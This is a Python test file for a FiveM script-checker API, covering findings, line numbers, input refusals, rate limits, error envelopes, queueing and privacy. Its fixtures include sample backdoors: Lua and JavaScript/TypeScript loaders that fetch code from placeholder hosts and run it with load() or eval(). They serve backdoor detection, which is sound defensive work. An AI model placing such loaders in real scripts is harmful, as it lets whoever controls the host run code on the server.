"""Tests for the Script Checker's public API (checker_api.py, the /api/v1
routes in main.py, docs/api/checker-v1.md).

Covers:
  - a check's shape: versions, framework, summary (totals, note → info),
    findings with the path as sent, 1-based lines, hint and docs_url
  - a known backdoor pattern, in Lua, JavaScript and TypeScript
  - line numbers exact for the submitted content across several files with
    LF, CRLF, lone-CR line endings and a byte-order mark
  - empty files, too many files, too large (a file, the total, the body),
    the wrong extension, unsafe paths, schema errors — each a 400 (or 413)
    in {"error": {"code", "message"}} that names no submitted value
  - the 429: the web checker's per-IP bucket, shared, with Retry-After; the
    API ceiling, the CSRF guard, 404, 405 and a 500 in the same envelope,
    while every other path keeps FastAPI's own shape
  - /rules (catalog, ETag, 304) and /check/health
  - the routes and schemas in OpenAPI, and the reference doc's curl examples
  - nothing stored but counters, no AI call, a log line of counts only
  - the version pair pinned to the catalog

Run directly:  python3 tests/test_checker_api.py
"""
import asyncio
import io
import json
import os
import re
import sys
import time
import unittest
import zipfile
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), os.pardir))

import httpx
from fastapi.testclient import TestClient
from sqlalchemy import create_engine, inspect, text
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

import ai_generator
import checker_api
import checker_stats
import rate_limit
import script_checker as sc
from models import Base, CheckerStat, get_db
import main

REPO = Path(__file__).resolve().parents[2]
DOC = REPO / "docs" / "api" / "checker-v1.md"

MANIFEST = "fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client/main.lua'\nserver_script 'server/main.lua'\n"
BACKDOOR = ("local version = '1.0'\n"
            "\n"
            "PerformHttpRequest('https://updates.example.invalid/v', function(code, body)\n"
            "    load(body)()\n"
            "end)\n")


def lines_of(content: str) -> "list[str]":
    """The content's lines the way an editor numbers them (LF, CRLF, CR)."""
    return content.lstrip("\ufeff").splitlines()


class _Api(unittest.TestCase):
    def setUp(self):
        engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
        Base.metadata.create_all(engine)
        self.Session = sessionmaker(bind=engine)
        self.db = self.Session()

        def override_db():
            db = self.Session()
            try:
                yield db
            finally:
                db.close()
        main.app.dependency_overrides[get_db] = override_db
        self.client = TestClient(main.app)
        rate_limit.checker_limiter.reset()
        rate_limit.api_limiter.reset()

    def tearDown(self):
        self.db.close()
        main.app.dependency_overrides.pop(get_db, None)
        rate_limit.checker_limiter.reset()
        rate_limit.api_limiter.reset()

    def check(self, files, **extra):
        return self.client.post("/api/v1/check", json={"files": files, **extra})

    def ok(self, files, **extra) -> dict:
        r = self.check(files, **extra)
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def refused(self, response, status=400, code="bad_input") -> str:
        self.assertEqual(response.status_code, status, response.text)
        body = response.json()
        self.assertEqual(set(body), {"error"}, body)
        self.assertEqual(set(body["error"]), {"code", "message"}, body)
        self.assertEqual(body["error"]["code"], code, body)
        self.assertTrue(body["error"]["message"].strip(), body)
        return body["error"]["message"]


class HappyPathTest(_Api):
    def test_a_check_has_the_documented_shape(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": "fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client/main.lua'\n"
                                                              "dependency 'qb-core'\n"},
                        {"path": "client/main.lua", "content": "local QBCore = exports['qb-core']:GetCoreObject()\n"
                                                               "local QBCore = exports['qb-core']:GetCoreObject()\n"}],
                       framework="qbcore", client="mcp", client_version="1.0.0")
        self.assertEqual(set(body), {"checker_version", "rules_version", "framework", "summary", "findings", "notes"})
        self.assertEqual(body["checker_version"], checker_api.CHECKER_VERSION)
        self.assertEqual(body["rules_version"], checker_api.RULES_VERSION)
        self.assertEqual(body["framework"], "QBCore")
        self.assertEqual(body["summary"], {"errors": 1, "warnings": 0, "info": 1})
        self.assertEqual([(f["rule_id"], f["severity"], f["file"], f["line"]) for f in body["findings"]],
                         [("manifest-game-invalid", "error", "fxmanifest.lua", 2),
                          ("lua-duplicate-framework-local", "info", "client/main.lua", 2)])
        for f in body["findings"]:
            self.assertEqual(set(f), {"rule_id", "severity", "file", "line", "column", "message", "hint", "docs_url"})
            self.assertIsNone(f["column"])
            self.assertEqual(f["hint"], sc.RULES[f["rule_id"]]["fix"])
            self.assertTrue(f["docs_url"].startswith("https://www.rpforge.co/"))
        self.assertEqual(body["notes"], [])

    def test_a_clean_resource_has_no_findings(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                        {"path": "client/main.lua", "content": "RegisterCommand('hi', function() print('hi') end)\n"},
                        {"path": "server/main.lua", "content": "AddEventHandler('onResourceStart', function() end)\n"}])
        self.assertEqual(body["summary"], {"errors": 0, "warnings": 0, "info": 0})
        self.assertEqual(body["findings"], [])

    def test_a_finding_names_the_path_as_it_was_sent(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                        {"path": "client\\main.lua", "content": "local f = io.open('x')\n"},
                        {"path": "./server/main.lua", "content": "x = = 1\n"}])
        self.assertEqual(sorted((f["rule_id"], f["file"]) for f in body["findings"]),
                         [("lua-restricted-library", "client\\main.lua"), ("lua-syntax-error", "./server/main.lua")])

    def test_summary_counts_every_finding_and_a_note_says_how_many_are_listed(self):
        client = "".join("local QBCore = {}\n" for _ in range(31))
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST}, {"path": "client/main.lua", "content": client}])
        self.assertEqual(body["summary"]["info"], 30)
        self.assertEqual(len(body["findings"]), sc.MAX_FINDINGS_PER_RULE)
        self.assertTrue(any("30 times" in n for n in body["notes"]), body["notes"])

    def test_findings_are_ordered_by_severity(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": "fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client/main.lua'\n"},
                        {"path": "client/main.lua", "content": "local ESX = nil\nlocal ESX = nil\nlocal p = package.path\n"}])
        severities = [f["severity"] for f in body["findings"]]
        self.assertEqual(severities, sorted(severities, key=["error", "warning", "info"].index))
        self.assertEqual(set(severities), {"error", "warning", "info"})

    def test_a_resource_sent_inside_its_folder_is_read_from_it(self):
        body = self.ok([{"path": "my-shop/fxmanifest.lua", "content": "fx_version 'cerulean'\ngame 'gtav'\nserver_script 'server.lua'\n"},
                        {"path": "my-shop/server.lua", "content": "SaveResourceFile('my-shop', 'a.json', '{}', -1)\n"
                                                                  "SaveResourceFile('qb-core', 'b.json', '{}', -1)\n"}])
        self.assertEqual([(f["rule_id"], f["file"], f["line"]) for f in body["findings"]],
                         [("manifest-game-invalid", "my-shop/fxmanifest.lua", 2),
                          ("save-resource-file-other-resource", "my-shop/server.lua", 2)])

    def test_folders_without_a_manifest_keep_their_meaning(self):
        # client/ says the script runs on the client; it is never stripped as a wrapper.
        body = self.ok([{"path": "client/a.lua", "content": "local f = io.open('x')\n"},
                        {"path": "client/b.lua", "content": "print(1)\n"}])
        self.assertEqual([(f["rule_id"], f["file"]) for f in body["findings"]], [("lua-restricted-library", "client/a.lua")])
        self.assertIn("No fxmanifest.lua was included, so the manifest checks were skipped.", body["notes"])

    def test_framework_and_client_take_any_case_and_extra_fields_are_ignored(self):
        self.ok([{"path": "fxmanifest.lua", "content": MANIFEST}], framework="ESX", client="VSCode", future_field=1)

    def test_ts_and_sql_and_legacy_manifests_are_accepted(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                        {"path": "__resource.lua", "content": "resource_manifest_version '44febabe-d386-4d18-afbe-5e627f4af937'\n"},
                        {"path": "web/src/app.ts", "content": "const n: number = 1;\nexport default n;\n"},
                        {"path": "install.sql", "content": "CREATE TABLE IF NOT EXISTS shop (id INT);\n"},
                        {"path": "web/index.html", "content": "<!doctype html><p>hi</p>\n"},
                        {"path": "data/items.json", "content": "{\"a\": 1}\n"}])
        self.assertEqual(body["findings"], [])


class ClientParityTest(_Api):
    """A resource checked from an editor gets what the web page's zip upload
    gets. integrations/checker-client/test/fixtures/my_shop.json is one the zip
    upload reports three errors in; on 2026-11-20 the clients sent it without
    its dist folder, without its windows-1252 file and without the folder's
    name, and the answer was 0 errors and one false note. The client's own
    tests (test/parity.test.ts) pin the request it sends for the fixture now;
    this builds that request and the zip from the same file."""

    FIXTURE = REPO / "integrations" / "checker-client" / "test" / "fixtures" / "my_shop.json"
    # Rules that need the zip's whole file list, which a client does not send.
    ZIP_ONLY = {"manifest-file-missing", "manifest-pattern-matches-nothing"}
    ORDER = ["fxmanifest.lua", "client/legacy.lua", "dist/server.js", "server/main.lua"]    # as collectResource sends them

    def setUp(self):
        super().setUp()
        self.shop = json.loads(self.FIXTURE.read_text(encoding="utf-8"))
        self.assertEqual(sorted(self.shop["files"]), sorted(self.ORDER))

    def by_zip(self) -> dict:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for path, f in self.shop["files"].items():
                zf.writestr(f"{self.shop['name']}/{path}", f["text"].encode(f["encoding"]))
        r = self.client.post("/checker/check/zip", files={"file": ("my_shop.zip", buf.getvalue(), "application/zip")})
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def by_client(self, under_folder=True) -> dict:
        prefix = f"{self.shop['name']}/" if under_folder else ""
        return self.ok([{"path": prefix + path, "content": self.shop["files"][path]["text"]} for path in self.ORDER],
                       client="mcp", client_version="0.1.0")

    def test_the_fixture_is_what_the_review_used(self):
        self.assertEqual(self.shop["name"], "my_shop")
        self.assertEqual(self.shop["files"]["client/legacy.lua"]["encoding"], "windows-1252")
        with self.assertRaises(UnicodeDecodeError):         # not UTF-8 on disk: the old client skipped it
            self.shop["files"]["client/legacy.lua"]["text"].encode("windows-1252").decode("utf-8")
        self.assertIn("dist/server.js", self.shop["files"]["fxmanifest.lua"]["text"])

    def test_the_zip_upload_finds_three_errors(self):
        web = self.by_zip()
        self.assertEqual((web["errors"], web["warnings"], web["minor"]), (3, 0, 0))
        self.assertEqual(sorted((f["rule"], f["file"], f["line"]) for f in web["findings"]),
                         [("backdoor-remote-code", "client/legacy.lua", 2),
                          ("backdoor-remote-code", "dist/server.js", 2),
                          ("save-resource-file-other-resource", "server/main.lua", 1)])

    def test_the_clients_request_finds_what_the_zip_upload_finds(self):
        web, api = self.by_zip(), self.by_client()
        name = self.shop["name"] + "/"
        from_zip = [(f["rule"], checker_api.SEVERITY[f["severity"]], f["file"], f["line"], f["message"], f["fix"])
                    for f in web["findings"] if f["rule"] not in self.ZIP_ONLY]
        from_client = [(f["rule_id"], f["severity"], f["file"].removeprefix(name), f["line"], f["message"], f["hint"])
                       for f in api["findings"]]
        self.assertEqual(sorted(from_client), sorted(from_zip))
        self.assertEqual(len(from_client), 3)
        self.assertEqual(api["summary"], {"errors": 3, "warnings": 0, "info": 0})
        self.assertEqual(api["framework"], web["framework"])
        self.assertEqual(api["notes"], web["notes"])
        # every path comes back as it was sent, so the client can take the folder off again
        self.assertTrue(all(f["file"].startswith(name) for f in api["findings"]), api["findings"])

    def test_without_the_folders_name_the_own_export_is_not_known(self):
        # What the clients sent until 2026-11-20, had they sent every file: the
        # resource's own export is reported as an undeclared dependency. The
        # write into another resource was missed too until 2026-11-26; a name
        # written into SaveResourceFile is judged without the folder's name now.
        body = self.by_client(under_folder=False)
        rules = sorted(f["rule_id"] for f in body["findings"])
        self.assertEqual(rules, ["backdoor-remote-code", "backdoor-remote-code", "manifest-undeclared-dependency",
                                 "save-resource-file-other-resource"])
        write = next(f for f in body["findings"] if f["rule_id"] == "save-resource-file-other-resource")
        self.assertEqual((write["file"], write["line"]), ("server/main.lua", 1))


class BackdoorTest(_Api):
    def test_downloaded_code_that_is_run_is_an_error_on_its_line(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                        {"path": "server/main.lua", "content": BACKDOOR}])
        hit = next(f for f in body["findings"] if f["rule_id"] == "backdoor-remote-code")
        self.assertEqual((hit["severity"], hit["file"], hit["line"]), ("error", "server/main.lua", 3))
        self.assertIn("updates.example.invalid", hit["message"])
        self.assertGreaterEqual(body["summary"]["errors"], 1)

    def test_javascript_and_typescript_loaders(self):
        js = "const https = require('https');\nhttps.get('https://cdn.example.invalid/x', (res) => { res.on('data', (d) => eval(d)); });\n"
        ts = ("import * as https from 'https';\n"
              "interface Reply<T> { data: T }\n"
              "https.get('https://cdn.example.invalid/x', (res: any) => { res.on('data', (d: string) => eval(d)); });\n")
        body = self.ok([{"path": "server/loader.js", "content": js}, {"path": "web/src/loader.ts", "content": ts}])
        self.assertEqual(sorted((f["rule_id"], f["file"], f["line"]) for f in body["findings"]),
                         [("backdoor-remote-code", "server/loader.js", 2), ("backdoor-remote-code", "web/src/loader.ts", 3)])

    def test_ordinary_typescript_is_quiet(self):
        ts = ("import { useState } from 'react';\n"
              "type Handler<T extends object = {}> = (data: T) => Promise<void>;\n"
              "export async function load<T>(url: string): Promise<T> { const r = await fetch(url); return (await r.json()) as T; }\n"
              "const pattern = /eval\\(/g;\n"
              "window.addEventListener('message', (e: MessageEvent<{ action: string }>) => console.log(e.data.action));\n"
              "fetch(`https://${host}/items`).then((r) => r.json()).then((items: unknown[]) => setItems(items));\n"
              "const enumMap: Record<string, number> = { a: 1 } satisfies Record<string, number>;\n")
        body = self.ok([{"path": "web/src/App.ts", "content": ts}])
        self.assertEqual(body["findings"], [])


class LineNumberTest(_Api):
    def test_lines_are_exact_for_the_submitted_content_in_every_file(self):
        manifest = ("fx_version 'cerulean'\r\n"
                    "-- a comment\r\n"
                    "game 'gtav'\r\n"
                    "client_script 'client/main.lua'\r\n"
                    "server_script 'server/main.lua'\r\n")
        client = "local a = 1\nlocal b = 2\n\nlocal c = = 3\n"
        server = "-- header\r\n\r\n" + BACKDOOR.replace("\n", "\r\n")
        shared = "local x = 1\rlocal ESX = nil\rlocal ESX = nil\r"
        js = "\ufeff// loader\n\nconst https = require('https');\nhttps.get('https://cdn.example.invalid/x', (r) => r.on('data', (d) => eval(d)));\n"
        sent = {"fxmanifest.lua": manifest, "client/main.lua": client, "server/main.lua": server,
                "shared/config.lua": shared, "web/loader.js": js}
        body = self.ok([{"path": p, "content": c} for p, c in sent.items()])
        got = {(f["rule_id"], f["file"]): f["line"] for f in body["findings"]}
        self.assertEqual(got, {("manifest-game-invalid", "fxmanifest.lua"): 3,
                               ("lua-syntax-error", "client/main.lua"): 4,
                               ("backdoor-remote-code", "server/main.lua"): 5,
                               ("lua-duplicate-framework-local", "shared/config.lua"): 3,
                               ("backdoor-remote-code", "web/loader.js"): 4})
        expected_text = {"manifest-game-invalid": "gtav", "lua-syntax-error": "= =", "backdoor-remote-code": "https://",
                         "lua-duplicate-framework-local": "local ESX"}
        for (rule, path), line in got.items():
            self.assertIn(expected_text[rule], lines_of(sent[path])[line - 1], (rule, path, line))

    def test_a_manifest_saved_with_a_byte_order_mark_is_read(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": "\ufeff" + MANIFEST}])
        self.assertEqual(body["findings"], [])


class RefusalTest(_Api):
    def test_empty_files_are_checked_and_an_empty_list_is_refused(self):
        body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST}, {"path": "config.lua", "content": ""}])
        self.assertEqual(body["findings"], [])
        self.ok([{"path": "config.lua", "content": ""}])
        self.assertEqual(self.refused(self.check([])), "Add at least one file.")

    def test_too_many_files(self):
        files = [{"path": f"client/{i}.lua", "content": "print(1)\n"} for i in range(51)]
        message = self.refused(self.check(files))
        self.assertIn("51 files", message)
        self.assertIn(str(sc.MAX_FILES), message)
        self.ok(files[:50])

    def test_too_large(self):
        line = "-- padding\n"
        big = line * (sc.MAX_FILE_BYTES // len(line) + 1)
        self.assertIn("over 1 MB", self.refused(self.check([{"path": "server.lua", "content": big}])))
        part = line * (700_000 // len(line))
        message = self.refused(self.check([{"path": f"s{i}.lua", "content": part} for i in range(3)]))
        self.assertIn("more than 2 MB", message)
        # A body past checker_api.MAX_BODY_BYTES is refused before it is read,
        # whether it declares its length or streams.
        oversized = json.dumps({"files": [{"path": "a.lua", "content": "x" * (checker_api.MAX_BODY_BYTES + 10)}]}).encode()
        self.refused(self.client.post("/api/v1/check", content=oversized, headers={"Content-Type": "application/json"}),
                     413, "payload_too_large")
        chunks = (oversized[i:i + 65536] for i in range(0, len(oversized), 65536))
        self.refused(self.client.post("/api/v1/check", content=chunks, headers={"Content-Type": "application/json"}),
                     413, "payload_too_large")

    def test_wrong_extension(self):
        for path in ("html/style.css", "logo.png", "server.cfg", "Makefile", "README.md", "web/index.htm"):
            message = self.refused(self.check([{"path": path, "content": "x"}]))
            self.assertIn(f"'{path}' is not a code file", message)
            self.assertIn(".lua, .sql, .ts", message)

    def test_unsafe_and_duplicate_paths(self):
        for path in ("../secret.lua", "/etc/x.lua", "C:\\server\\x.lua", "client/", "a/../../b.lua"):
            self.refused(self.check([{"path": path, "content": "print(1)"}]))
        self.assertIn("listed twice", self.refused(self.check([{"path": "a.lua", "content": ""},
                                                               {"path": "./A.lua", "content": ""}])))

    def test_schema_errors_are_one_sentence_without_the_value_sent(self):
        cases = [
            ({"framework": "auto"}, "files is required."),
            ({"files": [{"content": "x"}]}, "files[0].path is required."),
            ({"files": [{"path": "a.lua", "content": 7}]}, "files[0].content"),
            ({"files": [{"path": "a.lua", "content": ""}], "framework": "vrp-secret-value"}, "framework:"),
            ({"files": [{"path": "a.lua", "content": ""}], "client": "jetbrains"}, "client:"),
            ({"files": [{"path": "a.lua", "content": ""}], "client_version": "9" * 65}, "client_version:"),
            ({"files": "fxmanifest.lua"}, "files:"),
        ]
        for payload, expected in cases:
            message = self.refused(self.client.post("/api/v1/check", json=payload))
            self.assertIn(expected, message, payload)
            self.assertNotIn("vrp-secret-value", message)
            self.assertNotIn("jetbrains", message)
        self.assertEqual(self.refused(self.client.post("/api/v1/check", content=b"{not json",
                                                       headers={"Content-Type": "application/json"})),
                         "The request body is not valid JSON.")
        self.assertIn("JSON object", self.refused(self.client.post("/api/v1/check", json=[1, 2])))

    def test_text_that_is_not_text_is_bad_input(self):
        raw = json.dumps({"files": [{"path": "a.lua", "content": "print('\ud800')"}]})
        message = self.refused(self.client.post("/api/v1/check", content=raw, headers={"Content-Type": "application/json"}))
        self.assertIn("UTF-8", message)


class RateLimitTest(_Api):
    def test_the_web_checkers_bucket_is_shared_and_its_429_says_when(self):
        files = [{"path": "fxmanifest.lua", "content": MANIFEST}]
        with mock.patch.object(rate_limit, "checker_limiter", rate_limit.RateLimiter(3, 3600, "checker")):
            self.ok(files)
            self.assertEqual(self.client.post("/checker/check", json={"files": [{"name": "fxmanifest.lua",
                                                                                   "content": MANIFEST}]}).status_code, 200)
            self.ok(files)
            r = self.check(files)
            message = self.refused(r, 429, "rate_limited")
            self.assertIn("3 checks in the last hour", message)
            self.assertGreater(int(r.headers["Retry-After"]), 0)
            # the web checker is out of checks too, in its own shape
            web = self.client.post("/checker/check", json={"files": [{"name": "fxmanifest.lua", "content": MANIFEST}]})
            self.assertEqual(web.status_code, 429)
            self.assertEqual(web.json()["detail"]["error"], "rate_limited")
            # neither the catalog nor the health check counts
            self.assertEqual(self.client.get("/api/v1/rules").status_code, 200)
            self.assertEqual(self.client.get("/api/v1/check/health").status_code, 200)

    def test_the_bucket_is_per_network_from_the_trusted_header(self):
        files = [{"path": "fxmanifest.lua", "content": MANIFEST}]
        with mock.patch.dict(os.environ, {"CLIENT_IP_HEADER": "cf-connecting-ip"}), \
                mock.patch.object(rate_limit, "checker_limiter", rate_limit.RateLimiter(1, 3600, "checker")):
            first = {"cf-connecting-ip": "203.0.113.7"}
            self.assertEqual(self.client.post("/api/v1/check", json={"files": files}, headers=first).status_code, 200)
            self.refused(self.client.post("/api/v1/check", json={"files": files}, headers=first), 429, "rate_limited")
            other = {"cf-connecting-ip": "198.51.100.9"}
            self.assertEqual(self.client.post("/api/v1/check", json={"files": files}, headers=other).status_code, 200)

    def test_the_api_ceiling_answers_in_the_same_shape(self):
        with mock.patch.object(rate_limit, "api_limiter", rate_limit.RateLimiter(1, 60, "api")):
            self.assertEqual(self.client.get("/api/v1/check/health").status_code, 200)
            r = self.client.get("/api/v1/check/health")
            self.refused(r, 429, "rate_limited")
            self.assertIn("Retry-After", r.headers)
            self.assertEqual(set(self.client.get("/credits/packs").json()), {"detail"})


class EnvelopeTest(_Api):
    def test_not_found_and_wrong_method(self):
        self.refused(self.client.get("/api/v1/nothing-here"), 404, "not_found")
        self.refused(self.client.get("/api/v1"), 404, "not_found")
        r = self.client.get("/api/v1/check")
        self.refused(r, 405, "method_not_allowed")
        self.assertEqual(r.headers.get("allow"), "POST")
        self.refused(self.client.post("/api/v1/rules"), 405, "method_not_allowed")
        # every other path keeps FastAPI's own shape
        self.assertEqual(self.client.get("/no-such-page").json(), {"detail": "Not Found"})

    def test_a_page_on_another_origin_is_refused(self):
        r = self.client.post("/api/v1/check", json={"files": [{"path": "a.lua", "content": ""}]},
                             headers={"Origin": "https://elsewhere.example"})
        self.refused(r, 403, "forbidden")

    def test_an_error_on_our_side_is_a_500_in_the_same_shape(self):
        client = TestClient(main.app, raise_server_exceptions=False)
        with mock.patch.object(sc, "check", side_effect=RuntimeError("boom")):
            r = client.post("/api/v1/check", json={"files": [{"path": "a.lua", "content": "print(1)"}]})
            self.refused(r, 500, "internal_error")
            self.assertNotIn("boom", r.text)
            web = client.post("/checker/check", json={"files": [{"name": "a.lua", "content": "print(1)"}]})
            self.assertEqual((web.status_code, web.text), (500, "Internal Server Error"))

    def test_a_busy_checker_is_a_503_with_retry_after(self):
        # no free turn: the check waits CHECKER_API_WAIT_SECONDS and is told so
        with mock.patch.object(main, "_checker_slots", main.asyncio.Semaphore(0)), \
                mock.patch.object(main, "CHECKER_API_WAIT_SECONDS", 0.05):
            r = self.check([{"path": "a.lua", "content": "print(1)"}])
        self.refused(r, 503, "busy")
        self.assertEqual(r.headers["Retry-After"], "60")


class QueueTest(_Api):
    """API checks and web checks take the same turn, but never the same
    queue: on 2026-11-20 eight parallel 2 MB API checks from one network made
    a web check wait its whole 20 seconds and get a 503."""

    CHECK_SECONDS = 1.0      # stands for the 5 s a 2 MB check may take
    WEB_WAIT = 3.5           # … and for the web checker's 20 s: under four checks long
    API_WAIT = 0.4           # … and for the API's 2 s: under half a check

    def run_burst(self, api_checks=8):
        """`api_checks` API checks at once, then one web check while they are
        all running or waiting — real requests through the app, the checks in
        real worker threads. [(status, seconds, response)] for the API checks,
        and the same triple for the web check."""
        real = sc.check

        def slow(files, **kw):
            time.sleep(self.CHECK_SECONDS)
            return real(files, **kw)

        async def post(http, path, body):
            started = time.monotonic()
            r = await http.post(path, json=body)
            return r.status_code, time.monotonic() - started, r

        async def burst():
            api_body = {"files": [{"path": "a.lua", "content": "print(1)"}]}
            web_body = {"files": [{"name": "a.lua", "content": "print(1)"}]}
            transport = httpx.ASGITransport(app=main.app)
            with mock.patch.object(main, "_checker_slots", asyncio.Semaphore(main.CHECKER_SLOTS)):
                async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as http:
                    api = [asyncio.ensure_future(post(http, "/api/v1/check", api_body)) for _ in range(api_checks)]
                    await asyncio.sleep(self.API_WAIT / 4)       # every API check is in line first
                    web = await post(http, "/checker/check", web_body)
                    return await asyncio.gather(*api), web

        with mock.patch.object(sc, "check", slow), \
                mock.patch.object(main, "CHECKER_WAIT_SECONDS", self.WEB_WAIT), \
                mock.patch.object(main, "CHECKER_API_WAIT_SECONDS", self.API_WAIT, create=True):
            return asyncio.run(burst())

    def test_a_burst_of_api_checks_does_not_starve_a_web_check(self):
        _api, (web_status, web_seconds, web) = self.run_burst()
        self.assertEqual(web_status, 200, web.text)
        # it waited for the check that was running, never for the line behind it
        self.assertLess(web_seconds, 3 * self.CHECK_SECONDS)
        self.assertLess(web_seconds, self.WEB_WAIT)

    def test_an_api_check_that_cannot_start_soon_is_told_busy(self):
        api, _web = self.run_burst()
        self.assertEqual({status for status, _, _ in api}, {200, 503})
        self.assertGreaterEqual(sum(status == 200 for status, _, _ in api), main.CHECKER_SLOTS)
        busy = [(seconds, r) for status, seconds, r in api if status == 503]
        self.assertGreaterEqual(len(busy), 8 - 2 * main.CHECKER_SLOTS)
        for seconds, r in busy:
            self.refused(r, 503, "busy")
            self.assertEqual(r.headers["Retry-After"], "60")
            self.assertLess(seconds, self.CHECK_SECONDS)        # told after the short wait, not the web one

    def test_the_waits(self):
        self.assertEqual(main.CHECKER_WAIT_SECONDS, 20.0)       # the web checker's wait is unchanged
        self.assertGreaterEqual(main.CHECKER_API_WAIT_SECONDS, 1.0)
        self.assertLessEqual(main.CHECKER_API_WAIT_SECONDS, 2.5)
        # The longest a web check waits: every API check ahead of it has
        # started within the API wait, and the last of those runs its budget.
        worst = main.CHECKER_API_WAIT_SECONDS + sc.CHECK_BUDGET_SECONDS * main.CHECKER_SLOTS
        self.assertLess(worst, main.CHECKER_WAIT_SECONDS / 2)


class RulesTest(_Api):
    def test_the_catalog(self):
        r = self.client.get("/api/v1/rules")
        self.assertEqual(r.status_code, 200)
        rules = r.json()
        self.assertIsInstance(rules, list)
        self.assertEqual([x["rule_id"] for x in rules], list(sc.RULES))
        for x in rules:
            self.assertEqual(set(x), {"rule_id", "severity", "title", "description", "hint", "docs_url"})
            original = sc.RULES[x["rule_id"]]
            self.assertEqual(x["severity"], {"note": "info"}.get(original["severity"], original["severity"]))
            self.assertEqual((x["title"], x["description"], x["hint"]), (original["title"], original["why"], original["fix"]))
        self.assertIn("info", {x["severity"] for x in rules})

    def test_cacheable_with_an_etag_that_is_the_rules_version(self):
        r = self.client.get("/api/v1/rules")
        self.assertEqual(r.headers["etag"], f'"{checker_api.RULES_VERSION}"')
        self.assertEqual(r.headers["cache-control"], "public, max-age=3600")
        for sent in (r.headers["etag"], f'W/{r.headers["etag"]}', f'"other", {r.headers["etag"]}', "*"):
            again = self.client.get("/api/v1/rules", headers={"If-None-Match": sent})
            self.assertEqual((again.status_code, again.content), (304, b""), sent)
            self.assertEqual(again.headers["etag"], r.headers["etag"])
        self.assertEqual(self.client.get("/api/v1/rules", headers={"If-None-Match": '"stale"'}).status_code, 200)

    def test_a_check_is_never_cached(self):
        r = self.check([{"path": "a.lua", "content": "print(1)"}])
        self.assertEqual(r.headers["cache-control"], "no-store")

    def test_health(self):
        r = self.client.get("/api/v1/check/health")
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.json(), {"ok": True, "checker_version": checker_api.CHECKER_VERSION})


class OpenApiTest(unittest.TestCase):
    def setUp(self):
        self.spec = main.app.openapi()

    def schema(self, ref_holder: dict) -> dict:
        ref = ref_holder["$ref"].rsplit("/", 1)[-1]
        return self.spec["components"]["schemas"][ref]

    def test_the_routes_and_their_schemas(self):
        paths = self.spec["paths"]
        self.assertEqual(set(paths["/api/v1/check"]), {"post"})
        self.assertEqual(set(paths["/api/v1/rules"]), {"get"})
        self.assertEqual(set(paths["/api/v1/check/health"]), {"get"})
        check = paths["/api/v1/check"]["post"]
        self.assertEqual(check["tags"], ["checker-api"])
        request = self.schema(check["requestBody"]["content"]["application/json"]["schema"])
        self.assertEqual(set(request["properties"]), {"files", "framework", "client", "client_version"})
        self.assertEqual(request["required"], ["files"])
        self.assertEqual(request["properties"]["framework"]["enum"], list(checker_api.FRAMEWORKS))
        response = self.schema(check["responses"]["200"]["content"]["application/json"]["schema"])
        self.assertEqual(set(response["properties"]),
                         {"checker_version", "rules_version", "framework", "summary", "findings", "notes"})
        finding = self.spec["components"]["schemas"]["ApiFinding"]
        self.assertEqual(set(finding["properties"]),
                         {"rule_id", "severity", "file", "line", "column", "message", "hint", "docs_url"})
        self.assertEqual(finding["properties"]["severity"]["enum"], ["error", "warning", "info"])
        for status in ("400", "413", "429", "503"):
            self.assertEqual(self.schema(check["responses"][status]["content"]["application/json"]["schema"]),
                             self.spec["components"]["schemas"]["ApiError"], status)
        self.assertIn("Retry-After", check["responses"]["429"]["headers"])
        # a schema error is a 400 here, never FastAPI's 422
        self.assertNotIn("422", check["responses"])
        self.assertEqual(set(check["responses"]), {"200", "400", "413", "429", "503", "4XX", "5XX"})
        rules = paths["/api/v1/rules"]["get"]["responses"]["200"]["content"]["application/json"]["schema"]
        self.assertEqual(rules["type"], "array")
        self.assertEqual(set(self.schema(rules["items"])["properties"]),
                         {"rule_id", "severity", "title", "description", "hint", "docs_url"})
        health = paths["/api/v1/check/health"]["get"]["responses"]["200"]["content"]["application/json"]["schema"]
        self.assertEqual(set(self.schema(health)["properties"]), {"ok", "checker_version"})


class PrivacyTest(_Api):
    def test_nothing_is_stored_but_counters_and_no_ai_is_called(self):
        fake = mock.Mock(name="anthropic")
        marker = "secret-marker-string"
        with mock.patch.object(ai_generator, "_anthropic_client", fake), \
                mock.patch.object(ai_generator, "_client", mock.Mock(name="httpx")) as local:
            body = self.ok([{"path": "fxmanifest.lua", "content": MANIFEST},
                            {"path": "server/private_name.lua", "content": BACKDOOR + f"-- {marker}\n"}],
                           client="vscode", client_version="0.3.1")
            self.assertEqual(fake.mock_calls, [])
            self.assertEqual(local.mock_calls, [])
        self.assertTrue(body["findings"])
        stats = {s.key: s.count for s in self.db.query(CheckerStat).all()}
        self.assertEqual((stats["checks"], stats["checks:api"], stats["api:vscode"]), (1, 1, 1))
        self.assertEqual(stats["rule:backdoor-remote-code"], 1)
        for table in inspect(self.db.get_bind()).get_table_names():
            for row in self.db.execute(text(f"SELECT * FROM {table}")).all():
                self.assertNotIn(marker, str(row), table)
                self.assertNotIn("private_name", str(row), table)
        self.ok([{"path": "a.lua", "content": ""}])
        self.assertEqual(self.db.query(CheckerStat).filter_by(key="api:other").one().count, 1)
        view = checker_stats.admin_view(self.db, sc.RULES)
        self.assertEqual(view["by_mode"]["api"], 2)
        self.assertEqual(view["by_client"], {"mcp": 0, "vscode": 1, "web": 0, "other": 1})

